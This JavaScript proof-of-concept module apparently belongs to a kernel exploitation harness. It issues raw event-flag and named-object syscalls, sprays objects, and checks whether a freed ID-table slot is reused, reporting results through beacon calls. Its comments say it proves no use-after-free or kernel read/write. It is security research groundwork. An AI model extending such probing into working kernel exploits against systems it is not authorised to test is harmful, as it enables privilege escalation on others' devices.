// EVF/namedobj lifecycle diagnostic. It reports syscall IDs and ID-table slot
// reuse; it does not by itself prove page reuse, a UAF, or kernel R/W.
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = true;

var EVFRACE_CREATE_COUNT = 70;
var EVFRACE_NAMEDOBJ_COUNT = 40;
var evfrace_ids = [];
var evfrace_pending_ids = [];
var evfrace_namedobj_ids = [];
var evfrace_probe_id = -1;
var evfrace_cleanup_meta = [];

function evfrace_result(value) {
  if (value === null || value === undefined) return null;
  try {
    if (typeof value === 'bigint') return Number(BigInt.asIntN(64, value));
    var n = Number(value);
    return Number.isFinite(n) ? n : null;
  } catch (e) { return null; }
}

function evfrace_valid_id(value) {
  return Number.isSafeInteger(value) && value > 0 && value <= 0xffff;
}

function evfrace_slot(id) { return id & 0x1fff; }
function evfrace_generation(id) { return (id >>> 13) & 7; }

function poc_run() {
  var round = Number(globalThis.POC_ROUND) || 0;
  var t = native_context.targets;
  var calls = [];

  if (round === 0) {
    var evf_name = malloc(0x20);
    write_string(evf_name, 'evf');
    for (var i = 0; i < EVFRACE_CREATE_COUNT; i++) {
      calls.push({ rax: 538, address: t.syscall_wrapper, args: [evf_name, 0] });
    }
    return calls;
  }

  if (round === 1) {
    // Use the IDs returned by round 0; don't infer them from first/last IDs.
    for (var i = 0; i < evfrace_ids.length; i++) {
      calls.push({ rax: 539, address: t.syscall_wrapper, args: [evfrace_ids[i]] });
    }
    var nobj_name = malloc(0x20);
    write_string(nobj_name, 'nobj');
    for (var j = 0; j < EVFRACE_NAMEDOBJ_COUNT; j++) {
      calls.push({ rax: 557, address: t.syscall_wrapper, args: [nobj_name, 0x41414141 + j] });
    }
    var probe_name = malloc(0x20);
    write_string(probe_name, 'probe');
    calls.push({ rax: 538, address: t.syscall_wrapper, args: [probe_name, 0] });
    return calls;
  }

  if (round === 2) {
    evfrace_cleanup_meta = [];
    for (var k = 0; k < evfrace_pending_ids.length; k++) {
      calls.push({ rax: 539, address: t.syscall_wrapper, args: [evfrace_pending_ids[k]] });
      evfrace_cleanup_meta.push('evf');
    }
    for (var m = 0; m < evfrace_namedobj_ids.length; m++) {
      calls.push({ rax: 558, address: t.syscall_wrapper, args: [evfrace_namedobj_ids[m]] });
      evfrace_cleanup_meta.push('namedobj');
    }
    if (evfrace_valid_id(evfrace_probe_id)) {
      calls.push({ rax: 539, address: t.syscall_wrapper, args: [evfrace_probe_id] });
      evfrace_cleanup_meta.push('probe');
    }
    return calls;
  }

  return null;
}

function poc_done() {
  var round = Number(globalThis.POC_ROUND) || 0;
  var results = globalThis.POC_PREV;
  if (!Array.isArray(results)) {
    beacon('EVF_ERR', 'round=' + round + '|results=missing');
    return true;
  }

  if (round === 0) {
    evfrace_ids = [];
    var create_fail = 0;
    for (var i = 1; i <= EVFRACE_CREATE_COUNT; i++) {
      var id = evfrace_result(results[i]);
      if (evfrace_valid_id(id)) evfrace_ids.push(id);
      else create_fail++;
    }
    var pid0 = evfrace_result(results[0]);
    var contiguous = evfrace_ids.length > 0;
    for (var j = 1; j < evfrace_ids.length; j++) {
      if (evfrace_ids[j] !== evfrace_ids[0] + j) contiguous = false;
    }
    beacon('EVF_R0', 'pid=' + pid0 + '|requested=' + EVFRACE_CREATE_COUNT + '|created=' + evfrace_ids.length + '|failed=' + create_fail + '|first=' + (evfrace_ids[0] || -1) + '|last=' + (evfrace_ids[evfrace_ids.length - 1] || -1) + '|contiguous=' + (contiguous ? 1 : 0));
    beacon('EVF_IDS', 'ids=' + evfrace_ids.join(','));
    return evfrace_ids.length > 0 ? false : true;
  }

  if (round === 1) {
    var del_ok = 0, del_fail = 0;
    evfrace_pending_ids = [];
    for (var d = 0; d < evfrace_ids.length; d++) {
      var dres = evfrace_result(results[1 + d]);
      if (dres === 0) del_ok++;
      else { del_fail++; evfrace_pending_ids.push(evfrace_ids[d]); }
    }

    var named_start = 1 + evfrace_ids.length;
    evfrace_namedobj_ids = [];
    var named_fail = 0;
    for (var n = 0; n < EVFRACE_NAMEDOBJ_COUNT; n++) {
      var nid = evfrace_result(results[named_start + n]);
      if (evfrace_valid_id(nid)) evfrace_namedobj_ids.push(nid);
      else named_fail++;
    }
    evfrace_probe_id = evfrace_result(results[named_start + EVFRACE_NAMEDOBJ_COUNT]);

    var probe_slot = evfrace_valid_id(evfrace_probe_id) ? evfrace_slot(evfrace_probe_id) : -1;
    var probe_gen = evfrace_valid_id(evfrace_probe_id) ? evfrace_generation(evfrace_probe_id) : -1;
    var old_match = -1;
    for (var s = 0; s < evfrace_ids.length; s++) {
      if (evfrace_slot(evfrace_ids[s]) === probe_slot) { old_match = evfrace_ids[s]; break; }
    }
    var old_gen = evfrace_valid_id(old_match) ? evfrace_generation(old_match) : -1;
    var gen_delta = (old_gen >= 0 && probe_gen >= 0) ? ((probe_gen - old_gen) & 7) : -1;
    var pid1 = evfrace_result(results[0]);

    beacon('EVF_R1', 'pid=' + pid1 + '|deleteRequested=' + evfrace_ids.length + '|delOk=' + del_ok + '|delFail=' + del_fail + '|namedRequested=' + EVFRACE_NAMEDOBJ_COUNT + '|nobjOk=' + evfrace_namedobj_ids.length + '|nobjFail=' + named_fail + '|probe=' + (evfrace_probe_id === null ? -1 : evfrace_probe_id));
    beacon('EVF_ID_REUSE', 'probeSlot=0x' + (probe_slot >= 0 ? probe_slot.toString(16) : 'none') + '|probeGen=' + probe_gen + '|oldId=' + old_match + '|oldGen=' + old_gen + '|genDelta=' + gen_delta + '|sameSlot=' + (old_match >= 0 ? 1 : 0) + '|scope=id-table-only');
    beacon('EVF_SCOPE', 'pageOverlap=not-measured|UAF=not-proven|kernelRW=not-proven');
    return false;
  }

  if (round === 2) {
    var evf_clean = 0, named_clean = 0, clean_fail = 0;
    for (var c = 0; c < evfrace_cleanup_meta.length; c++) {
      var cres = evfrace_result(results[1 + c]);
      if (cres === 0) {
        if (evfrace_cleanup_meta[c] === 'namedobj') named_clean++;
        else evf_clean++;
      } else clean_fail++;
    }
    beacon('EVF_CLEAN', 'evf=' + evf_clean + '|namedobj=' + named_clean + '|fail=' + clean_fail + '|calls=' + evfrace_cleanup_meta.length);
    return true;
  }

  return true;
}
